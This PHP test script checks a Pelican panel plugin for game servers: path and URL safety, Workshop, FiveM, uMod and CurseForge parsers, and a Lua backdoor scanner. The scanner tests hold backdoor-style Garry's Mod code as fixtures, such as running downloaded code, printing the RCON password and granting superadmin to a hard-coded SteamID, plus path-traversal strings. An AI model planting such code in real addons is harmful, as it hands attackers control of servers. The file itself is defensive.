<?php

// Checks for DUTC Games' rules: which eggs fit, paths and addresses, the backdoor patterns, .gma packs and the
// parsers for Steam, FiveM, uMod and CurseForge answers. Runs against a Pelican install's autoloader:
//   php plugins/dutc-games/tests/checks.php /var/www/pelican

use Carbon\CarbonImmutable;
use WindingDuke77\DutcGames\Filament\Server\Pages\ModLibrary;
use WindingDuke77\DutcGames\Filament\Server\Pages\Workshop;
use WindingDuke77\DutcGames\Games;
use WindingDuke77\DutcGames\Services\BackupFirst;
use WindingDuke77\DutcGames\Services\CurseForge;
use WindingDuke77\DutcGames\Services\FiveM;
use WindingDuke77\DutcGames\Services\LuaScanner;
use WindingDuke77\DutcGames\Services\ModPresets;
use WindingDuke77\DutcGames\Services\ModRunner;
use WindingDuke77\DutcGames\Services\Steam;
use WindingDuke77\DutcGames\Services\Umod;

$panel = rtrim($argv[1] ?? '/var/www/pelican', '/');
$loader = require "$panel/vendor/autoload.php";
$loader->setPsr4('WindingDuke77\\DutcGames\\', __DIR__ . '/../src/');

$failed = 0;
$check = function (string $name, mixed $actual, mixed $expected) use (&$failed): void {
    if ($actual !== $expected) {
        $failed++;
        echo "FAIL $name\n  expected " . var_export($expected, true) . "\n  got      " . var_export($actual, true) . "\n";
    }
};

// Eggs: whole words of the name, or a tag or feature, any case.
$config = require __DIR__ . '/../config/dutc-games.php';
$fits = fn (string $tool, string $name, array $tags = [], array $features = []) => Games::eggFits($config[$tool], $name, $tags, $features);
$check('gmod egg', $fits('backdoor_scanner', 'Garrys Mod'), true);
$check("gmod with apostrophe", $fits('workshop', "Garry's Mod (Reworked)"), true);
$check('rust egg', $fits('rust', 'Rust'), true);
$check('rust staging', $fits('rust', 'Rust Staging'), true);
$check('trust is not rust', $fits('rust', 'Trust Server'), false);
$check('minecraft is not gmod', $fits('backdoor_scanner', 'Paper'), false);
$check('fivem', $fits('fivem', 'FiveM'), true);
$check('hytale', $fits('hytale', 'hytale'), true);
$check('fastdl tf2', $fits('fastdl', 'Team Fortress 2'), true);
$check('tag match any case', Games::eggFits(['tags' => ['gmod']], 'Something', ['GMod'], []), true);
$check('feature match', Games::eggFits(['features' => ['fastdl']], 'Something', [], ['fastdl']), true);
$check('nothing set', Games::eggFits([], 'Garrys Mod', ['gmod'], []), false);

// Paths may not climb out of the server folder.
foreach (['garrysmod/addons', 'oxide/plugins', 'Server/mods', 'a..b/c'] as $ok) {
    $check("safePath allows $ok", Games::safePath($ok), true);
}
foreach (['', '..', '../x', 'a/../b', 'a/..', '/etc', 'a\\b', "a\0b", 'a/./b', 'a//b', "a\nb"] as $bad) {
    $check('safePath refuses ' . json_encode($bad), Games::safePath($bad), false);
}
foreach (['Kits.cs', 'Perfect Parries-0.7.0.jar'] as $ok) {
    $check("safeName allows $ok", Games::safeName($ok), true);
}
foreach (['', '.', '..', 'a/b', 'a\\b', "a\0", str_repeat('x', 201)] as $bad) {
    $check('safeName refuses ' . json_encode($bad), Games::safeName($bad), false);
}

// Addresses: https, the given hosts or below them, no credentials or ports.
$check('url ok', Games::allowedUrl('https://edge.forgecdn.net/files/1/2/x.jar', ['forgecdn.net']), true);
foreach (['http://edge.forgecdn.net/x', 'https://forgecdn.net.evil.example/x', 'https://evilforgecdn.net/x', 'https://u:p@edge.forgecdn.net/x', 'https://edge.forgecdn.net:8443/x', 'ftp://edge.forgecdn.net/x', '', null] as $bad) {
    $check('url refuses ' . json_encode($bad), Games::allowedUrl($bad, ['forgecdn.net']), false);
}

// Backdoor patterns: the worst finding on each line.
$scanner = new LuaScanner($config['backdoor_scanner']['net_names'], $config['backdoor_scanner']['strings']);
$worst = fn (string $code) => $scanner->scan($code)[0]['severity'] ?? null;
foreach ([
    'runs downloaded code' => ['http.Fetch("https://x.example/p", function(b) RunString(b) end)', 'high'],
    'runs a net message' => ['net.Receive("x", function() RunString(net.ReadString()) end)', 'high'],
    'runs encoded code' => ['CompileString(string.char(112,114,105,110,116), "x")()', 'high'],
    'hidden global name' => ['_G["\x52\x75\x6e\x53\x74\x72\x69\x6e\x67"](code)', 'high'],
    'RunString through _G' => ['_G["RunString"](code)', 'high'],
    'rcon password' => ['print(GetConVarString("RCON_PASSWORD"))', 'high'],
    'superadmin for a SteamID' => ['if ply:SteamID() == "STEAM_0:1:1234567" then ply:SetUserGroup("superadmin") end', 'high'],
    'superadmin for a SteamID64' => ['if ply:SteamID64() == "76561198000000000" then ply:SetUserGroup( \'superadmin\' ) end', 'high'],
    'known net name' => ['util.AddNetworkString("ZimbaBackDoor")', 'high'],
    'known text' => ['-- loader from KVACDOOR', 'high'],
    'character codes' => ['local s = string.char(72,101,108,108,111,32,119,111,114,108,100)', 'medium'],
    'escaped bytes' => ['local s = "\72\101\108\108\111\32\119\111\114"', 'medium'],
    'sends the address' => ['http.Post("https://x.example", {ip = game.GetIPAddress()})', 'medium'],
    'RunString alone' => ['RunString(code)', 'low'],
    'very long line' => [str_repeat('a', 5000), 'low'],
    'normal net code' => ['net.Receive("my_addon_sync", function() local s = net.ReadString() print(s) end)', null],
    'similar net name' => ['util.AddNetworkString("ZimbaBackDoorFix")', null],
    'superadmin check only' => ['if ply:IsUserGroup("superadmin") then end', null],
    'plain fetch' => ['http.Fetch("https://api.example/x", function(b) print(b) end)', null],
] as $name => [$code, $severity]) {
    $check("scan: $name", $worst($code), $severity);
}
$two = $scanner->scan("http.Fetch(url, cb)\nlocal a = 1\nRunString(x)");
$check('scan: run in a file that downloads', [$two[0]['line'] ?? null, $two[0]['severity'] ?? null], [3, 'medium']);
$check('scan: snippet is valid UTF-8', mb_check_encoding($scanner->scan("RunString(\"\xff\xfe\")")[0]['code'] ?? '', 'UTF-8'), true);
$check('scan: at most 50 per file', count($scanner->scan(str_repeat("RunString(x)\n", 80))), 50);

// .gma packs: header, required content list, entries, then the files in entry order.
$lua = 'RunString(code)';
$gma = 'GMAD' . chr(3) . pack('P', 1) . pack('P', 2) . "\0" . "Test\0Description\0Author\0" . pack('V', 1)
    . pack('V', 1) . "lua/autorun/a.lua\0" . pack('P', strlen($lua)) . pack('V', 0)
    . pack('V', 2) . "materials/x.vmt\0" . pack('P', 3) . pack('V', 0)
    . pack('V', 0) . $lua . 'vmt' . pack('V', 0);
$check('gma lua files', LuaScanner::gmaLuaFiles($gma), ['lua/autorun/a.lua' => $lua]);
$check('gma cut short', LuaScanner::gmaLuaFiles(substr($gma, 0, 60)), []);
$check('not a gma', LuaScanner::gmaLuaFiles('LZMA...' . str_repeat("\0", 40)), []);
$check('gma complete', LuaScanner::gmaComplete($gma), true);
$check('gma missing its last file', LuaScanner::gmaComplete(substr($gma, 0, -6)), false);
$check('gma without a file list end', LuaScanner::gmaComplete(substr($gma, 0, 70)), false);

// Workshop input and workshop.lua.
$check('ids from links and numbers', Steam::parseIds("https://steamcommunity.com/sharedfiles/filedetails/?id=160250458&searchtext=wire\n104691717, 104691717"), [['160250458', '104691717'], []]);
$check('workshop link', Steam::parseIds('https://steamcommunity.com/workshop/filedetails/?id=1838303608')[0], ['1838303608']);
$check('rejects other text', Steam::parseIds('abc https://evil.example/?id=1')[1], ['abc', 'https://evil.example/?id=1']);
$check('ids in workshop.lua', Steam::luaIds("resource.AddWorkshop( \"\" )\n-- resource.AddWorkshop(\"1\")\nresource.AddWorkshop(\"160250458\") -- Wiremod\nresource.AddWorkshop( '104691717' )"), ['160250458', '104691717']);
$check('workshop.lua text', Steam::workshopLua(['160250458' => "Wire\nmod"], '30 Nov 2026'), "-- Players download these Workshop addons when they join. Written by the panel on 30 Nov 2026.\n\nresource.AddWorkshop(\"160250458\") -- Wire mod\n");
$check('direct url to https', Workshop::directUrl('http://cloud-3.steamusercontent.com/ugc/1/ABC/'), 'https://cloud-3.steamusercontent.com/ugc/1/ABC/');
$check('no direct url', Workshop::directUrl(''), null);
$check('direct url other host', Workshop::directUrl('https://evil.example/x'), null);

// FiveM builds.
$hash = str_repeat('a', 40);
$check('build from name', FiveM::buildUrl("38435-$hash"), "https://runtime.fivem.net/artifacts/fivem/build_proot_linux/master/38435-$hash/fx.tar.xz");
$check('build number', FiveM::buildNumber("https://runtime.fivem.net/artifacts/fivem/build_proot_linux/master/38435-$hash/fx.tar.xz"), 38435);
foreach (['http://runtime.fivem.net/artifacts/fivem/build_proot_linux/master/1-' . $hash . '/fx.tar.xz', 'https://runtime.fivem.net/artifacts/fivem/build_server_windows/master/1-' . $hash . '/server.7z', "1-$hash/../x", 'https://evil.example/fx.tar.xz', '38435'] as $bad) {
    $check('build refuses ' . $bad, FiveM::buildUrl($bad), null);
}
$new = 'https://cfx-downloads.akamaized.net/prod/01a23105-a67f-78e3-9b08-b9484342f464/fx.tar.xz';
$check('new build address', FiveM::buildUrl($new), $new);
foreach (['http' . substr($new, 5), str_replace('fx.tar.xz', 'server.7z', $new), str_replace('/prod/', '/prod/../', $new), str_replace('cfx-downloads', 'other', $new), $new . '?x=1', "$new\n"] as $bad) {
    $check('new build refuses ' . json_encode($bad), FiveM::buildUrl($bad), $bad === "$new\n" ? $new : null);
}
$page = '<script id="__NEXT_DATA__" type="application/json">' . json_encode(['props' => ['pageProps' => ['legacy' => [
    'latest' => ['linux' => [['downloadURL' => "https://runtime.fivem.net/artifacts/fivem/build_proot_linux/master/38781-$hash/fx.tar.xz"], ['downloadURL' => $new, 'subtitle' => 'build 38758'], ['downloadURL' => 'https://evil.example/fx.tar.xz']], 'windows' => [['downloadURL' => 'https://x.example/server.7z']]],
]]]]) . '</script>';
$check('builds on the download page', FiveM::pageBuilds($page), ["https://runtime.fivem.net/artifacts/fivem/build_proot_linux/master/38781-$hash/fx.tar.xz" => 38781, $new => 38758]);
$check('download page changed', FiveM::pageBuilds('<html></html>'), []);

// uMod.
$check('info version', Umod::infoVersion("namespace Oxide.Plugins\n{\n    [Info(\"Advanced Gather\", \"Khan\", \"2.0.4\")]\n"), '2.0.4');
$check('info version unquoted', Umod::infoVersion('[Info("A \"B\"", "C", 1.2)]'), '1.2');
$check('no info', Umod::infoVersion('class X {}'), null);
$check('umod plugin', Umod::plugin(['name' => 'Kits', 'download_url' => 'https://umod.org/plugins/Kits.cs', 'latest_release_version' => '4.4.10', 'url' => 'https://umod.org/plugins/kits'])['download'] ?? null, 'https://umod.org/plugins/Kits.cs');
$check('umod refuses odd download', Umod::plugin(['name' => 'Kits', 'download_url' => 'https://evil.example/Kits.cs']), null);
$check('umod refuses odd name', Umod::plugin(['name' => '../Kits', 'download_url' => 'https://umod.org/plugins/../Kits.cs']), null);

// CurseForge: the newest file, null address when only the website may serve it.
$files = [
    ['id' => 1, 'fileName' => 'old.jar', 'fileDate' => '2026-01-01T00:00:00Z', 'downloadUrl' => 'https://edge.forgecdn.net/files/1/old.jar'],
    ['id' => 2, 'fileName' => 'new.jar', 'fileDate' => '2026-10-01T00:00:00Z', 'downloadUrl' => null, 'displayName' => 'New 2'],
    ['id' => 3, 'fileName' => 'gone.jar', 'fileDate' => '2026-11-01T00:00:00Z', 'isAvailable' => false],
];
$check('newest file', CurseForge::newestFile($files), ['id' => 2, 'name' => 'new.jar', 'label' => 'New 2', 'url' => null]);
$check('no files', CurseForge::newestFile([]), null);
$check('project link only to curseforge', CurseForge::project(['id' => 5, 'name' => 'X', 'links' => ['websiteUrl' => 'https://evil.example']])['url'] ?? null, '');

// Mod presets: both scripts in bash, only what the admin must fill in is left open, and no empty folder can mean "everything".
foreach (array_keys(ModPresets::options()) as $key) {
    $preset = ModPresets::get($key);
    foreach ($preset as $which => $script) {
        $check("preset $key $which is bash and stops on errors", str_starts_with($script, "#!/bin/bash\n") && str_contains($script, 'set -euo pipefail'), true);
        $check("preset $key $which guards rm -rf", preg_match('/rm -rf (?!"\.\/\$\{FOLDER:\?\}")/', $script), 0);
    }
    $check("preset $key uninstall needs no address", ModRunner::usable($preset['uninstall']), true);
    $check("preset $key install asks for the address", ModRunner::usable($preset['install']), $key === 'empty');
}
$check('unknown preset', ModPresets::get('nope'), null);

// Mod Library: "Script updated" only when the admin changed the mod after it was installed on this server.
$installedAt = CarbonImmutable::parse('2026-12-01 10:00:00');
$check('script changed after install', ModLibrary::scriptUpdated($installedAt->addSecond(), $installedAt), true);
$check('script changed before install', ModLibrary::scriptUpdated($installedAt->subDay(), $installedAt), false);
$check('script changed in the same second', ModLibrary::scriptUpdated($installedAt, $installedAt), false);
$check('not installed', ModLibrary::scriptUpdated($installedAt, null), false);
$check('no change time', ModLibrary::scriptUpdated(null, $installedAt), false);
$check('empty script is not usable', ModRunner::usable("  \n"), false);

// Backup first: only with permission and a free slot.
$check('backup: free slot', BackupFirst::refusal(true, 3, 2), null);
$check('backup: no slots', is_string(BackupFirst::refusal(true, 0, 0)), true);
$check('backup: all slots used', is_string(BackupFirst::refusal(true, 3, 3)), true);
$check('backup: more used than the limit', is_string(BackupFirst::refusal(true, 2, 5)), true);
$check('backup: no permission', is_string(BackupFirst::refusal(false, 3, 0)), true);

echo $failed ? "$failed check(s) failed\n" : "all checks passed\n";
exit($failed ? 1 : 0);
